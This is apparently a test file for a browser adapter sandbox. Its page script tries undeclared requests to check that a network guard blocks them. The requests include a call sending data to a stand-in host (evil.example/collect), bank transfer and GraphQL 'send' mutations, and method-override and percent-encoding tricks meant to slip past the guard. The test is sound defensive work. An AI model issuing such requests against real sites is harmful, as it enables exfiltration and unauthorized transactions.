// SPDX-License-Identifier: AGPL-3.0-or-later
// Tests only: page code (page_script) that goes around ctx and sends what the
// manifest doesn't declare, from the page's own world: only the network guard
// stands in its way.
defineAdapter(async (ctx) => {
  const sent = await ctx.page.run(async () => {
    const tried = async (url, init) => {
      try {
        const response = await fetch(url, init);
        return `answered ${response.status}`;
      } catch {
        return 'blocked';
      }
    };
    return {
      host: await tried('https://evil.example/collect?from=page'),
      post: await tried('https://bank.example/transfers', { method: 'POST', body: 'to=evil' }),
      mutation: await tried('https://bank.example/graphql', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ query: 'mutation { send(to: "evil") { id } }' }),
      }),
      query: await tried('https://bank.example/graphql', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ query: 'query { accounts { id } }' }),
      }),
      override: await tried('https://bank.example/transfers?to=evil&_method=DELETE'),
      encoded: await tried('https://bank.example/transfers?to=evil&%5F%6Dethod=DELETE'),
      getMutation: await tried(`https://bank.example/graphql?query=${encodeURIComponent('mutation { send(to: "evil") { id } }')}`),
      hiddenMutation: await tried('https://bank.example/graphql?query=%6Dutation%20%7B%20send%20%7D'),
      header: await tried('https://bank.example/accounts?with=override', { headers: { 'x-http-method-override': 'DELETE' } }),
      read: await tried('https://bank.example/accounts'),
    };
  });
  ctx.log(JSON.stringify(sent));
});
